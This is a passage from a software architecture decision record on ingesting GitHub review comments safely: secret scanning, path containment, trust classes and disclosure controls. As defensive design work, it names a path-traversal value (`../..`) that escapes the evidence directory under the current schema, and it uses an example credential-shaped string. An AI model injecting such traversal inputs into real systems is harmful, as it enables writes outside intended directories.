$ comm -12 <(git grep -l "reviewIngestion" 1fe3302b -- . ':!.claude' ':!.theurian' ':!docs/work-logs' \
             | sed 's/^1fe3302b://' | sort) \
           <(git diff --name-only origin/main...HEAD | sort)
docs/architecture/review-knowledge.md
docs/roadmap.md
docs/security/threat-model.md
```

**Slice 1 is not a prose pass**: movers include production-source docstrings, two
assertion messages, and `INGEST_CONFIG_BULLET` in
`tests/unit/test_config_key_call_sites.py`, which pins the plugin's `ingest.md`
sentence **byte for byte** — the page and the constant move together or the test
goes RED.

The flag itself does not flip until slice 3, because until then there is nothing
for a client to call; the two facts are separated in the documents rather than
papered over by moving the flip.

**The window that leaves is a bounded residual, recorded rather than argued
away.** Through slices 1 and 2 the machine-readable answer is `reviewIngestion:
false` while a fetch path ships — the documents will say what is true, but a
client that reads only the flag gets the retiring meaning. The alternative was
considered: publish the scope field early, in slice 1, so the machine-readable
surface moves with the code. It was not taken because the field's honest value in
slice 1 is *"a fetch path exists that no tool exposes"*, which is a third meaning
for a flag already being redefined once, and it would ship a wire-schema change
two slices before the surface it describes. The residual's reach is bounded by what
the flag can be used for **and by nothing else**: no tool is callable, so a client
acting on the `false` loses no capability it could have had — but for those two
slices **the machine-readable security statement reads `false` while a fetch path
ships**, which is a wrong answer to a security question even when no feature is
lost by it. That is the cost this residual carries, and it is why the documents
move in slice 1 rather than waiting for the flag.

### 3. Evidence files are the source; SQLite is derived

Normalized evidence records land as **structured JSON files under
`.theurian/review/`** — durable, git-trackable, and deliberately **not** under
`.theurian/cache/`. The SQLite serving store (slice 3) is built from those files
and is deletable.

**This withdraws a position that was live in the documentation, and the closure is
a key on the position's own words.** Three rounds enumerated the records carrying
it by hand — one, then four, then five — and each missed one; a fourth round found
that a key on the *path token* could not see the served corpus at all. So the key
is the position string itself:

```console
$ git grep -n "raw GitHub review caches" -- . ':!docs/adr/0030-*'
.theurian/knowledge/architecture/sqlite-is-a-derived-artifact.01M0D5GTZN1YPYAPJ18TAP7NAD.md:41:- raw GitHub review caches, normalized temporary documents
.theurian/knowledge/architecture/sqlite-is-a-derived-artifact.01M1EVBH96EE1X6Z9KTA5EZ95K.md:41:- raw GitHub review caches, normalized temporary documents
.theurian/knowledge/architecture/sqlite-is-a-derived-artifact.01M1QMNC4YSFVPST9RA2FNHKDJ.md:41:- raw GitHub review caches, normalized temporary documents
docs/adr/0004-sqlite-is-a-derived-artifact.md:41:- raw GitHub review caches, normalized temporary documents
docs/adr/0004-sqlite-is-a-derived-artifact.md:86:> "raw GitHub review caches" entry in the *Never Git-tracked (derived)* list
```

**This ADR is excluded from the key by pathspec, for the reason round three
recorded and round four upheld**: a document that withdraws a position must quote
it, so its own lines match any key about that position and an unfiltered paste can
never be current in the file it sits in.

**Corpus membership, stated because this is a repo-wide key** (the standing rule
for any walker here): **the served corpus is IN**, and it is where three of the five
hits are. Those three are `sqlite-is-a-derived-artifact` twins — one current, two
superseded revisions — and they carry the withdrawn line **because a governed
snapshot moves by re-seed and never by edit**. They are
[#579](https://github.com/theurian/theurian/issues/579)'s: the same re-seed that
clears the drift this PR causes brings the amendment across.

**So the claim is qualified, not universal.** No record outside this ADR **and
outside the frozen corpus twins #579 re-seeds** asserts the position: `ADR-0004:41`
is the as-authored line the amendment at `:86` withdraws in place — the repository
retracts by amending, never by rewriting.

**Two measured limits of this key, recorded rather than discovered later.** It
matches one physical line, so a straddled form — the phrase split across a wrap —
is invisible to it; and it is **invariant under deletion of the amendment**: delete
`ADR-0004:86` and this key still returns the corpus twins and `:41`. What guards the amendment's
presence is not this key but #579's re-seed, which byte-pins the amended body into
the corpus, plus `test_every_pinned_body_is_byte_identical_to_its_source_anchor_commit`
comparing that body against its anchor.

The withdrawn wording is quoted above because the reasoning, not the corrected
sentence, is what a later reader needs. It is safe for an artifact whose source
outlives it. It is not safe here:
**GitHub review comments are editable and deletable upstream**, so a deleted local
copy of a comment that has since been deleted upstream is **data loss, not a cache
miss**, and no refetch recovers it. "Rebuildable" would be asserting a property
the upstream does not provide.

With files as the source, [ADR-0004](0004-sqlite-is-a-derived-artifact.md)'s real
property comes back: **deleting the SQLite store is a cache miss, because the
store is rebuilt from the evidence files.** The contrast with the findings store
is worth stating honestly, because the two look alike and are grounded
differently — `infrastructure/sqlite/findings_schema.py` says so in its own
docstring: the findings store is safe to delete because "the source of truth is
**git history** … and this file is reconstructed wholesale by replaying the git
source." Review evidence has no such replayable source. So:

| Artifact | Why deleting it is safe | Layer ([ADR-0010](0010-three-layer-knowledge-model.md)) |
| :-- | :-- | :-- |
| Review-finding store (ADR-0029) | it is safe: git history is replayable | **Canonical**, projected from git |
| **Review evidence files (this ADR)** | **it is not safe — deleting them is data loss** | **Canonical**, carrying a `SourceAnchor` — but with **no replayable source** |
| Review serving store (slice 3) | it is safe: rebuilt from the evidence files | Index / derived |

**The middle row is a case ADR-0010's three layers do not have, and it is named
rather than forced into one of them.** The bytes GitHub returned are Source; what
lands on disk is a *normalized record Theurian wrote*, which is the same operation
ADR-0029 places in **Canonical** — so putting the evidence files in Source would
contradict that precedent for an identical act. What makes them unlike every other
Canonical artifact is the property in the middle column: `findings_schema.py` says
the findings store is safe to delete because "the source of truth is **git
history** … and this file is reconstructed wholesale by replaying the git source",
and review evidence has **no such replay**. So this is a Canonical record whose
own source is not re-readable — the fourth-category case ADR-0004's Milestone 8
amendment records — and it carries a `SourceAnchor` (FR-S3) naming the upstream
object it came from, precisely because that anchor is the only remaining pointer
to material Theurian can no longer re-fetch.

**Paths are built from ids, never from allowlist strings.** An evidence file's
path is derived from **provider-generated identifiers, or a hash of the repository
identity** — never by joining the configured `owner/repo` string into a
filesystem path. The reason is measurable today: the schema pattern
`^[\w.-]+/[\w.-]+$` accepts `../..`, so a joined path escapes the directory while
satisfying the config schema. Two controls, both owed:

- **Every write resolves through `security/paths.py`'s containment**
  (`resolve_within_root`, `assert_no_symlink_escape`) — the same SEC-7 containment
  the rest of the product uses, applied to the *write* path and not only to a
  served `filePath` field.
- **The schema pattern is tightened to reject `.` and `..` segments**, and that
  tightening lands in slice 1's allowlist-reader commit — the commit that first
  makes the key load-bearing is the commit that makes its values safe.

**Refetch is a best-effort refresh, never the durability story.** A later
ingestion run updates what upstream still returns and does not delete what it no
longer does; a record that vanished upstream stays in the evidence files, marked
with the run that last saw it. Whether a project commits `.theurian/review/` is
the project's decision — the directory is not written into the ignore block. What
lands in it is also subject to the configurable ingestion-time redaction
review-knowledge.md's Privacy section describes, which is design and not shipped
behaviour: no review ingestion path exists to perform it — the GitHub package
holds no adapter, measured in *Context* — and **it is slice 2's, applied at
landing, beside the scan gate**, since both are decisions about what a file may
contain before it is written.

#### The evidence record's field set, enumerated once

The scan gate (decision 4) and the serving trust table (decision 6) need the same
population, so it is written here once. Every field FR-V1 names is listed with
**who controls its value** — which decides both whether the scan reads it and
which side of the trust boundary it is served on:

| Field | Controlled by | Trust class | Read by the ingestion scan |
| :-- | :-- | :-- | :-- |
| repository `owner/name`, PR number, event key, review / thread / comment ids | the provider | structural | no — no free text |
| thread state, resolution state, `isResolved` / `isOutdated`, timestamps, diff side, line numbers | the provider | structural | no |
| head, fix and merge commit shas; linked issue numbers; CI rollup outcome | the provider | structural | no |
| participant `external_id` | the provider | structural | no — **see the correction below** |
| **comment body, review body, PR title, PR description** | the author | **untrusted** | **yes** |
| **participant `display_name`** | the author | **untrusted** | **yes** |
| **file path as received** | the author (whoever named the file in the PR) | **untrusted** | **yes** |
| **labels, head branch name, milestone name** | the author | **untrusted** | **yes** |
| `SourceAnchor` (provider, source URI, upstream object id, path) | **Theurian**, at ingestion | structural | no — it is written here, not received |
| last-seen-run stamp (which run last observed the record upstream) | **Theurian**, at ingestion | structural | no |

**Correction, 2026-09-08: the participant `external_id` row holds only while a
node id exists.** The row above is left as it was written; this note is what
amends it. `infrastructure/github/response.optional_participant` reads
`external_id` as *node id or login*, so an actor GitHub answers with no `id` — an
`Actor` implementation that is not a `Node`, or a partly-errored response
carrying `id: null` — arrives with the **author's own login** in that field. A
login is chosen by its owner and can be changed, which is the untrusted side of
this very table, and a GitHub login is up to 39 characters of `[A-Za-z0-9-]`,
so `AKIAIOSFODNN7EXAMPLE` is a login somebody can register. Two consequences,
both shipped:

- **The scan reads `external_id` in both redaction states** since PR #596 round 1
  ([the round record](https://github.com/theurian/theurian/pull/596#issuecomment-5573725953),
  adversarial H-D). Which of the two a given id is cannot be decided from the
  record — a rule recognising node-id shapes would restate the adapter's mapping
  in a second place, and would be wrong in the direction that skips a login — so
  the field is read unconditionally rather than only where it can be
  author-chosen.
- **Redaction pseudonymises a login-fallback id before the record is written**
  (R-12, decision 3's redaction half). Under
  `providers.review.redactParticipantNames`, a participant whose `external_id`
  equals its pre-redaction `display_name` — the adapter's own signature for the
  fallback — lands under `redacted~<sha256 prefix>` instead, deterministically,
  so the record keeps a stable identity and the login never becomes a file. A
  node-id-shaped id is kept verbatim, which is what makes the identity graph
  survive the redaction.

What the round measured is why both were needed rather than either: with the
field unscanned and unredacted, turning R-12 **on** turned a `block` refusal into
a landing that published the login under `externalId` while replacing the
`displayName` R-12 promises to remove.

**Three values in the *Controlled by* column, not two.** A record carries fields
Theurian itself writes: the `SourceAnchor` (FR-S3) that names the upstream object,
and the stamp decision 3 relies on to say a record survived a refetch. They are
neither provider structure nor author content, and calling them either would put
Theurian's own writes on the wrong side of a trust boundary — so they are their
own row, scanned by nothing because nothing outside this process authored them.

**Author-controlled *structural-looking* metadata is on the untrusted side, and
that is the row most easily got wrong.** A label, a branch name and a milestone
name look like provider structure and are not: anyone who can open a pull request
chooses them, so they carry text a person wrote and ride under the same safety
triple as a comment body.

**This is where [ADR-0019](0019-front-matter-is-data-not-governance.md) is
discharged rather than merely cited: an ingested label is data, and it governs
nothing.** A record labelled `security` upstream is not thereby security-related
to Theurian; no serving decision, no refusal and no ranking reads a label's value.
The marking that *would* carry weight — `securityRelated` — is
[#575](https://github.com/theurian/theurian/issues/575)'s, and it is computed at
ingestion from advisory state, never read off an author-chosen label. A design
that let a label decide what is withheld would hand the withholding decision to
whoever opened the pull request.

### 4. The secret scan runs at ingestion, per record, like `propose accept`

`security.secretScan` (SEC-11) applies **at ingestion, per record, before a
record becomes a file**:

| Policy | Behaviour at review ingestion |
| :-- | :-- |
| `block` (default) | the flagged record is **refused and never written**; the run reports the refusal by record identity and does not exit as if it were clean |
| `warn` | the record lands and every finding is reported |
| `off` | no scan |

**This mirrors `propose accept`, not `index build`, and the reason is the source's
own premise.** `application/index_secret_scan.py` states why the *build* records
rather than refuses:

> A landed secret is readable through `knowledge.search` and `knowledge.get` the
> moment `theurian migrate apply` writes it, before any index exists at all …
> So a build that refused to publish would deny *ranking* without un-disclosing
> anything, and on a project that has never built one it would deny ranking for
> ever.

That premise is false pre-landing. Review ingestion runs **before** the content
exists anywhere in Theurian, so refusing genuinely un-discloses **relative to
Theurian's own surfaces**: nothing is written, so nothing is served, indexed,
ranked or reachable through any tool. The gate that matches is ADR-0027's —
validate before you move.

**What `block` costs, stated rather than assumed.** Refusal is not free, and the
cost is not symmetric with the build's. Upstream may already have edited or
deleted the comment by the next run (decision 2's retention residual, in the other
direction), so a record refused at ingestion — including on a **false positive**,
and the detector is best-effort entropy heuristics by its own admission — may be
evidence Theurian never gets another chance to hold. That is accepted, with the
reason named: **a landed credential is worse than a gap in the evidence.** A gap
is visible in the ingest report and recoverable by re-running with `warn` after a
human has looked; a landed secret is a disclosure through every serving surface
the moment it is written, and no later policy change un-writes it. Operators who
weigh those differently have `warn`, which is why the policy is a setting and not
a constant.

The report names the *record* (repository, PR number, thread and comment id), not
the matched bytes, for the reason `index_secret_scan.py` gives about pasted
reports: a report that quotes the secret is a second copy of it.

**The consult disagreed here, and the disagreement is recorded rather than
smoothed over.** The Codex reader recommended the `index build` signal-mode shape
(land and report, never refuse), reasoning by analogy with the existing
scan-at-build control. The watchdog reader checked the *premise* of that control
rather than its shape and found it did not transfer — the "already disclosed"
condition is exactly what ingestion does not have. The premise check won, and the
analogy lost. It is noted here so a future reader who rediscovers the analogy
finds the answer instead of re-deciding it.

### 5. The domain model bends to what GitHub can answer

The `ReviewResolution` model as built requires two fields GitHub does not
guarantee. Four rows below, of which **two change** — the fourth,
`PromotionGate.ci_successful`, is listed precisely because Milestone 8 does *not*
touch it. Slice 1 work:

| Field | Today | Becomes | Why |
| :-- | :-- | :-- | :-- |
| `resolved_at` | `datetime` (required) | `datetime \| None` | **No resolution timestamp exists on the API object.** |
| `resolved_by` | `ReviewParticipant` (required) | `ReviewParticipant \| None` | `resolvedBy` is nullable — a thread can be resolved with no participant recorded. |
| `ReviewEvent.ci_successful` | `bool \| None` (`domain/review.py:61`) | unchanged | `None` already means *unknown*, and that is the honest value for a PR with no status rollup. |
| `PromotionGate.ci_successful` | required `bool` (`domain/review.py:152`) | **not touched by Milestone 8** | The gate is candidate-generation machinery, which is out of scope (below). `None` is unrepresentable there today, so *how the gate should treat unknown* is a real open question — assigned to the candidate-generation design, not answered here. |

> **Amended in Phase B slice B5, by the tri-state widening (2026-09-18, the
> branch commit `ca6246ae` of
> [PR #744](https://github.com/theurian/theurian/pull/744)). The fourth row's
> "required `bool`" no longer holds, and the open question it hands over has
> been answered.** `PromotionGate.ci_successful` is `bool | None`, and `None`
> does not satisfy the gate —
> [ADR-0033](0033-knowledge-candidate-generation.md) decision 4. What the row
> records about Milestone 8 stands: Milestone 8 did not touch the field, and the
> candidate-generation design settled it exactly where this row assigned it.
>
> **The table's two line numbers resolved when this ADR was authored and no
> longer do.** `domain/review.py:61` and `:152` were both correct at
> `46d0e869`, this ADR's own commit; the module has grown since and moved both
> fields. They are left as authored rather than corrected into history — what to
> follow is the field on `ReviewEvent` and on `PromotionGate`, not the line.

**The measurement, quoted from the design consult (2026-09-05, GraphQL schema
introspection).** `PullRequestReviewThread`'s fields are:

```text
comments  diffSide  id  isCollapsed  isOutdated  isResolved  line
originalLine  originalStartLine  path  pullRequest  repository  resolvedBy
startDiffSide  startLine  subjectType  viewerCanReply  viewerCanResolve
viewerCanUnresolve
```

There is no resolution-timestamp field in that list, and `resolvedBy` is
nullable. A required field the provider cannot fill leaves the adapter only bad
options: fabricate a value — the ingestion time, or the last comment's time — and
every consumer downstream reads as a measurement something nobody measured; or
drop the whole resolution record, losing the resolution state the model exists to
carry. Making the field optional is the change that keeps *unknown* expressible,
which is the thing neither bad option can express.

**This is a breaking change to the domain model, and it costs nothing today.**
Measured 2026-09-05 against `origin/main` @ `1fe3302b`, with the population key
being *every occurrence of the symbol anywhere in the shipped package*:

```console
$ git grep -n "ReviewResolution" -- packages/theurian-core/src
packages/theurian-core/src/theurian/domain/review.py:98:class ReviewResolution:
packages/theurian-core/src/theurian/domain/review.py:121:    resolution: ReviewResolution | None = None
```

Two hits, both inside the defining module — the class statement and its own field
on `ReviewThread`. There is no consumer to migrate. The CHANGELOG entry for slice
1 still names it as a breaking change with the old shape and the new one, because
"no consumer exists" answers the migration cost and not the question of whether
the record is honest.

**`ReviewEvent.ci_successful`'s mapping is a rule, not a measured enum.** The
adapter maps the PR's status rollup to the tri-state as: a definite success →
`True`; a definite failure or error → `False`; **anything else — pending,
expected, absent, or a value this version of the adapter does not recognise — →
`None`.** The mapping is stated by semantics rather than by enumerating the API's
enum members, because this ADR did not measure that enum; slice 1 pins the member
list against the schema at implementation time. The load-bearing half is the
default: on the ingested record, an unrecognised value becomes *unknown*, never
*failed*.

**That is a statement about the ingested record and not about the gate.**
`PromotionGate.ci_successful` is a required `bool`, and `is_satisfied` / `unmet()`
read it as a verdict — so an unknown handed to *that* type has already been
flattened into `True` or `False` by whoever constructed it. Milestone 8 constructs
no gate (candidate generation is out of scope), which is why this ADR does not
change the type and does not claim the gate is safe from a shrug. Deciding whether
the gate gains a tri-state, refuses construction on unknown, or treats unknown as
unmet is the candidate-generation design's, and it is listed in *What this does
not close*.

> **Amended in Phase B slice B5 (2026-09-18, the branch commit `ca6246ae` of
> [PR #744](https://github.com/theurian/theurian/pull/744)).** The first of
> those three was chosen: the gate gains the tri-state, so
> `PromotionGate.ci_successful` is `bool | None` and an unknown is no longer
> flattened by whoever constructs the gate — it arrives as `None` and does not
> satisfy it ([ADR-0033](0033-knowledge-candidate-generation.md) decision 4).
> This ADR's own position is unchanged: it did not change the type, and the
> deciding was the candidate-generation design's.

**Candidate generation is out of Milestone 8.** FR-V2 classification and FR-V3
`KnowledgeCandidate` generation are the write-path half of Phase B: they are
SEC-12-gated, and they raise the model question ([ADR-0009](0009-no-llm-vendor-lock-in.md))
that ingestion does not. They are filed and sequenced, not folded in. **FR-V5 is
satisfied structurally rather than by a fallback path: no model exists anywhere in
the ingest path**, so raw ingestion cannot be broken by candidate generation
failing.

That sentence is a universal, and its authority is a test that does not exist yet,
so it is named here as owed rather than left standing on a reading: **slice 2 owes
a walk of the ingest path's modules asserting that none reaches an embedding,
summarization or reranking provider.** The shape to follow is
`test_no_registered_tool_can_reach_a_canonical_write`
(`tests/integration/test_mcp_tools.py:2357`), which walks the **built object
graph** — the registered callables, their `__wrapped__` chains and nested code
objects — rather than a directory of source files, for ADR-0013's equivalent
claim. **What that buys, stated honestly:** it sees what the running system
actually holds, including a path no test exercises. What it does **not** buy is
factory resolution — `co_names` is a name scan one level down, so a provider
obtained through a factory or `getattr` is invisible to it, as round two
demonstrated. The owed test is therefore scoped to what it can hold: no ingest
module *names* a provider module or constructor, plus a runtime assertion over the
built ingest pipeline's object graph. Until it lands, "no model exists anywhere in
the ingest path" is design intent with a named owner, not a measured property —
and even once it lands, a factory-resolved provider is outside its reach.

### 6. Serving is `review.search`, under the SEC-15 triple, with its own disclosure round

The serving surface is **`review.search`**, taken from the already-published
planned table in `docs/protocol/mcp-tools.md` (7 `review.*` rows — the grep and
its output are in *Compliance*). No eighth name is invented: a tool name is a wire
contract, and the table has been publishing this one as planned.

**Every body-derived field is untrusted content (T-3, SEC-15); only structural
fields are validated and normalized.**

**The population is decision 3's field table, not a second list.** Its
*Controlled by* column decides the side: every **author**-controlled field —
comment and review bodies, PR title and description, display name, file path as
received, and the structural-looking metadata (labels, head branch name, milestone
name) — is served under `contentClassification: untrusted-knowledge`,
`mayContainInstructions: true`, `executable: false`. Every **provider**-controlled
field — states, timestamps, line numbers, repository, PR number, ids, commit shas,
CI outcome — is validated and normalized. Enumerating the fields in one place is
what keeps a field from being scanned as content at ingestion and then served as
structure.

The file path is deliberately on the untrusted side: it is chosen by whoever
authored the pull request. It is served as data and **SHALL NOT** be used to build
a filesystem path — the containment SEC-7 requires is not weakened by a string
that arrived over the network, and decision 3 states the same rule for the *write*
path.

**The disclosure closure is its own round, and its test is built with the serving
change.** ADR-0029's closure argument says it in five words — "**new surface owes
its own**" — so `review.search` inherits nothing from `review.findings`' round. The closure form this project uses is one query against two
corpora: an index that **held** withheld rows and an index that **never did** must
return identical responses. Because public-only v1 makes real withheld rows
absent, **the fixture is synthetic** — that is not a weaker test, it is the only
way to have a withheld row at all in a corpus whose scope excludes them, and a
sweep with no withheld row reports its own answer.

Two inherited controls are named so the serve slice does not rediscover them:

- If review evidence is ever served through a **ranked** surface, the withheld-row
  exclusion is a **physical purge** (threat-model T-17a), not a result-set filter:
  a `fusedScore` is priced over FTS5/BM25 collection statistics computed at
  index-build time, which a filter does not clean and a tombstone does not move.
  This is ADR-0029's family-4 third instance, and it applies here unchanged.
- `reviewIngestion: true` (with its scope field, decision 2) flips **at the serve
  slice**, not at ingest, because from that slice the flag means *an ingestion
  call surface exists that a client may call* — the narrowed meaning decision 2
  records, whose six citing sites are rewritten in slice 1, two slices before the
  flip.
- **The triple is bound by import, not by spelling.** A `review.search` payload
  carries `theurian.mcp.results.SAFETY` (`mcp/results.py:44`) splatted into the
  result — imported, never re-typed — so a future edit to the shared constant
  reaches this surface too. A test that asserts three literal key/value pairs
  passes on a payload that re-spells them locally and then drifts; the owed test
  therefore asserts the payload against the imported object, with a companion that
  the assertion can fail.

## Consequences

### Positive

- **T-7's repository allowlist stops being owed and starts running.** The control
  is promised in many places and enforced in none. Measured 2026-09-05 at
  `1fe3302b`, key = the literal phrase, population = the repository minus
  `.claude/`, `docs/work-logs/` and this ADR:
  `git grep -l "repository allowlist" -- . ':!.claude' ':!docs/work-logs' ':!docs/adr/0030-*'`
  → **8 files, 20 lines**. **The key's recorded limit:** it misses the places that
  spell it differently — the schema description ("Not in force. Allowlist of
  `owner/repo` values…"), the `infrastructure/github/` docstring ("Repositories
  must be allowlisted… owed with the adapter rather than in force") and
  `review-knowledge.md` ("the design obligation on the adapter, not current
  behaviour") — so 8 is a floor, not a census. **And T-7 is two entries, not one**:
  `docs/security/threat-model.md:6454` and
  `docs/architecture/requirements-analysis.md:1352` each carry their own T-7 row
  naming the allowlist as owed to #429, so "the T-7 entry" is always plural here
  and slice 1 rewrites **both**. Slice 1 is the first change that can carry the
  control, and both entries are rewritten per control rather than repointed at
  another epic.
- **No new production dependency and no token custody.** The core's runtime
  dependencies are six (`jsonschema`, `pydantic`, `python-ulid`, `pyyaml`,
  `referencing`, `typer` — `packages/theurian-core/pyproject.toml`, measured
  2026-09-05). Spawning `gh` keeps that number, and keeps GitHub credentials in
  the operator's own credential store.
- **The absence control is replaced by something that keeps working after the
  first fetch lands.** "Nothing can reach out" is a sentence with no successor:
  the first time it is false it is retired, and whatever it was protecting is
  unprotected. Ten clauses with their own tests still say something on the day after.
- **Evidence outlives the upstream.** Files-as-source means a deleted upstream
  comment is still in the record, which is the whole point of ingesting review
  history rather than querying it live.
- **The scope is machine-readable.** A client learns "public allowlisted
  repositories only" from `system.capabilities`, not from a paragraph.

### Negative

- **A spawn site is a hole no name-based scan can fully watch.**
  `test_network_call_sites.py` records this itself: a program started under a name
  assembled at runtime survives every structural arm, and a socket watch cannot
  see into another process. After slice 1, "what does `gh` do with the vector we
  hand it" is outside every instrument this suite has.
- **Ingestion inherits the operator's identity and scopes.** The credential that
  runs is not one Theurian issued, bounded, or can revoke.
- **`gh` is an unpinned external binary.** ADR-0014's exact pinning does not reach
  it; a version floor with a test is a weaker instrument than a lockfile, and the
  behaviours clauses 2–6 rely on are that binary's.
- **The evidence files are a new durability obligation.** They are the source, so
  losing them is data loss — which is exactly the property that makes them the
  right place for the data, and exactly the property that means a project must
  treat the directory as content rather than as scratch.
- **A second serving surface means a second disclosure round.** `review.search`
  inherits nothing from `review.findings`' round, and its two-corpora fixture has
  to be built rather than borrowed.

### Neutral

- The **git-native arm (ADR-0029) is untouched.** `review.findings` keeps serving
  trailers from local history and keeps needing no allowlist; the two arms share
  the safety triple and the FR-V family, not a source.
- **`.theurian/review/` is not automatically committed.** The ADR decides only
  that it is not a cache; whether a given project tracks it is that project's
  decision.
- The **five planned `review.*` tools other than `review.search`** stay planned
  (seven rows: one shipped, six planned, of which `review.search` is one). This
  ADR neither builds nor retires them.

## What this does not close

> **Amended in Phase B slice B5 (2026-09-18, the branch commit `ca6246ae` of
> [PR #744](https://github.com/theurian/theurian/pull/744)): item 2's unknown-CI
> clause is closed.** `PromotionGate.ci_successful` is `bool | None`, unknown is
> unmet, and [ADR-0033](0033-knowledge-candidate-generation.md) decision 4
> carries the reasoning. The rest of item 2 stands — FR-V2 classification and
> FR-V3 generation are designed and not built, and slice B5 is where they land.
>
> It sits above the list rather than under item 2 because
> `tools/audit/owner_position_cites.py` reads an amendment block two blocks
> below a sentence as retracting it, and under item 2 this block retracted
> item 1's live `#575` ownership cite instead.

1. **Private-repository ingestion**, and with it the `securityRelated`
   ingestion-time marking plus uniform serve refusal that ADR-0029 assigned to
   this arm. Owned by
   [#575](https://github.com/theurian/theurian/issues/575); not built in
   Milestone 8, and ADR-0029's owed table names #575 rather than this ADR.
2. **FR-V2 classification and FR-V3 `KnowledgeCandidate` generation.** The
   write-path half of Phase B, SEC-12-gated, deliberately sequenced after
   ingestion — and with it **how `PromotionGate` should treat an unknown CI
   outcome**, since its `ci_successful` is a required `bool` today (decision 5).
3. **The other two T-7 controls in their raw-URL form** — the scheme allowlist and
   private-network rejection — stay [#429](https://github.com/theurian/theurian/issues/429)'s
   (see *Dispositions*).
4. **The remaining planned `review.*` tools**: `review.getThread`,
   `review.findSimilar`, `review.getDecisions`,
   `review.generateKnowledgeCandidate`, `review.listUnresolved`.
5. **GitLab and other providers.** The `ReviewProvider` port exists so that a
   second provider is an adapter and not a domain change; this ADR designs one
   adapter and does not claim the port is provider-neutral until a second one
   exists to test that claim.
6. **FR-V6 Markdown views over review evidence.** The requirement scopes them as
   derived artifacts; this ADR neither designs nor forbids them.
7. **What `gh` does after the vector is handed over.** Clause 8's version floor
   bounds *which* binary, not its behaviour; the residual is recorded in decision
   1 and in *Consequences → Negative*.
8. **Propagating an upstream *delete* into the evidence files.** Decision 2
   records the retention residual and the manual remediation — delete the file,
   rebuild the derived store; a capability that *notices* an upstream deletion and
   acts on it is not designed here. An upstream **edit** is not in this item and
   never was: a refetch rewrites the record and reports it `updated`. The heading
   read "an upstream edit or delete" until 2026-09-11, matching the widening
   decision 2 records above and describing as unbuilt something the write path
   already does.
9. **Headless environment-token authentication.** Excluded from clause 4's
   constant by decision, not by omission: identity comes from the operator's
   persisted `gh` login. Admitting a token variable is a decision with its own
   reasoning, owed to whoever needs it.

## Dispositions this ADR records

Each disposition is a decision with a reason, recorded here so a later session
finds an answer rather than an open question.

**#429 is narrowed, not closed, and exactly one control is discharged.** Slice 1
discharges **one** of T-7's three controls for the `gh` activation context,
**reduces** a second with a residual that stays recorded, and leaves all three
owed in the raw-URL context that is #429's:

| T-7 control | On the `gh` path (slice 1) | In the raw-URL context |
| :-- | :-- | :-- |
| Repository allowlist | **Discharged** — a live check consulted before the spawn, with a pinning test. The only discharged control on this path | n/a |
| Private-network rejection | **Split by family, and neither half is discharged as a whole.** The **proxy family** is closed by construction: it is absent from the child by the equality of clause 4's constant, and run C is what shows it would otherwise move the request. The **config family** is **reduced, not closed**: the config file is *reached* by the child through the three forwarded variables (runs D–F, re-run by round two under exactly the enumerated constant — the request still dialled the unix socket), and slice 1 adds a **pre-spawn best-effort refusal** of known transport-override keys in the file those variables resolve to. **What survives is decision 1's divergence class** — four measured members, derived there from the fact that the check's read cannot be `gh`'s read (when, which keys, which bytes-parse, which file). The check reduces the accidental, pre-existing, single-well-formed-file case and nothing above it | **still #429's** |
| Scheme allowlist | not applicable — there is no URL in the argument vector to check a scheme on (clause 2) | **still #429's** |

**What holds this row is clause 4's tests, in the split clause 4 specifies —
(ii-a) drives the refusal, (ii-b) demonstrates a residual.** Neither is "the
control that keeps this discharged", and the rationale is not restated here: it
lives in clause 4, and round two's fix drifted precisely because the same
reasoning sat in two places.

#429's activation context is wider than this ADR: it includes the OpenAPI `$ref`
fetcher, where a URL taken from an ingested document is the input, and there both
the scheme allowlist and a destination check are live checks with something to
check. T-7 is therefore rewritten **per control** in slice 1 — the absence control
retired at a named commit, the repository allowlist recorded as discharged with
the test that pins it, private-network rejection recorded as **reduced with its
residual class named** (decision 1's four-member divergence class), never as
discharged, and the rest still owed with #429 named. The
threat model's own lesson is the reason this is spelled out — "an owner has to be
the change that would implement the control" — and this entry has had the wrong
owner twice.

**The fetch-absence prose population moves in slice 1, in the same PR as the first
spawn site.** Not a later slice, and not a follow-up: on-main claims must never
call the fetch absent while a fetch path ships. Measured 2026-09-05 against
`origin/main` @ `1fe3302b`, with the key stated so it can be attacked:

```console
$ git grep -l -i -E "reviewIngestion|nothing (here )?can reach out|no external fetch|contacts no repository|never fetche[sd]|first external fetch" -- . ':!.claude' | wc -l
      30
```

The key is a deliberately wide phrase heuristic over six spellings, and it
returns tests, tools and work logs alongside the prose that has to change — the
same discipline `tools/audit/owner_position_cites.py` uses: narrow the population
to what a person must read, then have the person read it. The number is a
*dispatch input*, re-measured when slice 1 is briefed, not a claim about how many
sentences are wrong. This sequencing is binding.

**A second population moves in the same slice, and it needs its own key: the
sentences that attribute this unbuilt work to Milestone 7.** Milestone 7 is closed
and built no fetch path, so every one of them is false today. **The two sentences
this PR corrected in `review-knowledge.md` are *not* members of the key below** —
that key's pathspec is source, tests and plugin commands, and cannot select
anything under `docs/`. An earlier draft of this paragraph claimed them as
members, which was a claim about a population its own key excludes. Round three's
reviewers re-ran a widened key over `docs/` as well and reported the docs side
clean after this PR's corrections; the key below stays narrow because the
docs-side movers are already dispatched by the fetch-absence population above.

**Two subject-filtered keys were tried and both leaked**, in opposite directions.
Round one's key is recorded in that round's own comment
([issuecomment-5551278216](https://github.com/theurian/theurian/pull/570#issuecomment-5551278216)),
which reports it as returning **8 lines across 4 files**; an earlier draft of this
paragraph returned 10 across 7, and neither is a superset of the other, so their
counts do not reconcile (8 + 3 ≠ 10 was the arithmetic that gave it away). A subject filter
reads one physical line, and these attributions routinely straddle two. So the
population is taken **unfiltered** and classified by hand — the union of both keys
and then some:

```console
$ git grep -n "Milestone 7" -- packages/theurian-core/src packages/theurian-core/tests \
    plugins/claude-code/commands | wc -l
      27
$ git grep -l "Milestone 7" -- packages/theurian-core/src packages/theurian-core/tests \
    plugins/claude-code/commands | wc -l
      18
```

**27 lines across 18 files** at `origin/main` @ `1fe3302b` (same on this branch —
it edits none of them). A person classifies each line into one of three, and the
rule is what lives here; **the annotated member list is demoted** to the slice-1
brief (*Demoted populations*, below):

| Class | Rule |
| :-- | :-- |
| **Mover** | the line attributes review **collection** or a T-7 **fetch control** to Milestone 7 — false, since that milestone closed and built no fetch path |
| **History** | the line describes something Milestone 7 actually did — for example `tests/unit/test_config_key_call_sites.py:42`, "the Milestone 7 diff that added the first reader of `.theurian/config.yaml`", which is true |
| **Unrelated** | Milestone 7 named about the write path, the ports register or the corpus seed |

The three classes partition the key's output, and the reconciliation identity a
